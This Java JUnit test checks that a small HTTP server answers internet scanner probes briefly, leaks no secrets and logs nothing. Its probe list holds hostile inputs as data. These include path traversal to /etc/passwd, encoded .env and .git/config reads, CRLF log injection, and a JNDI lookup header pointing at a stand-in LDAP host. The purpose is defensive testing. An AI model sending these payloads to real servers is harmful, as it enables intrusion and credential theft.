package io.github.b077as.summer.web;

import io.github.b077as.summer.http.HttpServer;
import io.github.b077as.summer.http.Method;
import io.github.b077as.summer.http.ServerConfig;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.HexFormat;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.logging.Handler;
import java.util.logging.LogRecord;
import java.util.logging.Logger;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;

/** What scanners send to every address on the internet, the first four taken from the logs of real servers. */
class BotsTest {
    @TempDir Path dir;

    @Test void scannersGetAShortAnswerAndLeaveNothingInTheLog() throws Exception {
        Files.writeString(dir.resolve("index.html"), "welcome");
        Files.writeString(dir.resolve(".env"), "PASSWORD=x");
        Map<byte[], Integer> probes = new LinkedHashMap<>();
        probes.put(HexFormat.of().parseHex("300c020102600702010304008000"), 400);                        // an anonymous LDAP login
        probes.put(HexFormat.of().parseHex("1603010605010006010303" + "9ac30ce5ebc7d0bf".repeat(4)), 400);  // TLS to a port without it
        probes.put(get("/\\.\\.env"), 400);
        probes.put(get("/\\\\.env"), 400);
        probes.put(get("/.env"), 404);
        probes.put(get("/.git/config"), 404);
        probes.put(get("/%2eenv"), 404);
        probes.put(get("/%5c.env"), 404);
        probes.put(get("/../../../../etc/passwd"), 400);
        probes.put(get("/%2e%2e/%2e%2e/etc/passwd"), 400);
        probes.put(get("/..%2f..%2fapplication.properties"), 404);
        probes.put(get("/index.html%00.png"), 404);
        probes.put(get("/a%0d%0aINFO%20fake"), 404);
        probes.put(ascii("GET /wp-login.php HTTP/1.1\r\nHost: x\r\nUser-Agent: ${jndi:ldap://203.0.113.9/a}\r\n\r\n"), 404);
        probes.put(ascii("CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n"), 501);
        probes.put(ascii("GET http://example.com/x HTTP/1.1\r\nHost: example.com\r\n\r\n"), 404);
        probes.put(ascii("SSH-2.0-Go\r\n"), 400);
        probes.put(HexFormat.of().parseHex("0300002f2ae00000000000436f6f6b69653a"), 400);                // remote desktop

        List<LogRecord> logged = new CopyOnWriteArrayList<>();
        Handler listening = new Handler() {
            @Override public void publish(LogRecord record) {
                logged.add(record);
            }

            @Override public void flush() {
            }

            @Override public void close() {
            }
        };
        Logger logger = Logger.getLogger("io.github.b077as.summer");
        Router router = new Router(Optional.empty(), Optional.empty(), List.of(), List.of(), Optional.empty(), Map.of(), Map.of("static.dir", dir.toString()));
        router.add(Method.GET, "/hello", call -> call.text("hello"));
        try (HttpServer server = HttpServer.start(ServerConfig.builder().host("127.0.0.1").port(0).build(), router)) {
            logger.addHandler(listening);
            for (var probe : probes.entrySet()) {
                String text = new String(probe.getKey(), StandardCharsets.ISO_8859_1);
                String answer = answer(server.port(), probe.getKey());
                assertEquals("HTTP/1.1 " + probe.getValue(), answer.substring(0, Math.min(12, answer.length())), text);
                assertFalse(answer.contains("PASSWORD"), text);
            }
            assertEquals("HTTP/1.1 200", answer(server.port(), get("/hello")).substring(0, 12), "and it goes on");
            assertEquals(List.of(), logged.stream().map(LogRecord::getMessage).toList());
        } finally {
            logger.removeHandler(listening);
        }
    }

    private static byte[] ascii(String text) {
        return text.getBytes(StandardCharsets.US_ASCII);
    }

    private static byte[] get(String path) {
        return ascii("GET " + path + " HTTP/1.1\r\nHost: x\r\n\r\n");
    }

    private static String answer(int port, byte[] request) throws IOException {
        try (Socket socket = new Socket("127.0.0.1", port)) {
            socket.setSoTimeout(5_000);
            socket.getOutputStream().write(request);
            byte[] start = new byte[4096];
            int read = socket.getInputStream().read(start);
            return new String(start, 0, Math.max(0, read), StandardCharsets.ISO_8859_1);
        }
    }
}
